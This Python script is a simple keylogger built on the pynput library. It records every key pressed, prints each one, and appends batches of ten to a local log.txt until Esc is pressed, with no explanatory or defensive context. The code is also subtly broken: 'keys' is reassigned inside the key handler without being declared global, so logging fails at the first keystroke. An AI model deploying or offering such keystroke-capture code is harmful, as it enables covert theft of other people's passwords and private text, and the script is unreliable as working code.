import pynput
from pynput.keyboard import Key, Listener

##every amount of keys pressed will be logged to a file
count = 0
keys = []
def on_press(key):
    global count
    keys.append(key)
    count += 1
    try:
        print(f'Alphanumeric key {key.char} pressed')
    except AttributeError:
        print(f'Special key {key} pressed')
        
    if count >= 10:
        count = 0
        write_file(keys)
        keys = []

def write_file(keys):
    with open("log.txt", "a") as f:
        for key in keys:
            k = str(key).replace("'", "")
            if k.find("space") > 0:
                f.write('\n')
            elif k.find("Key") == -1:
                f.write(k)
                
def on_release(key):
    print(f'Key {key} released')
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()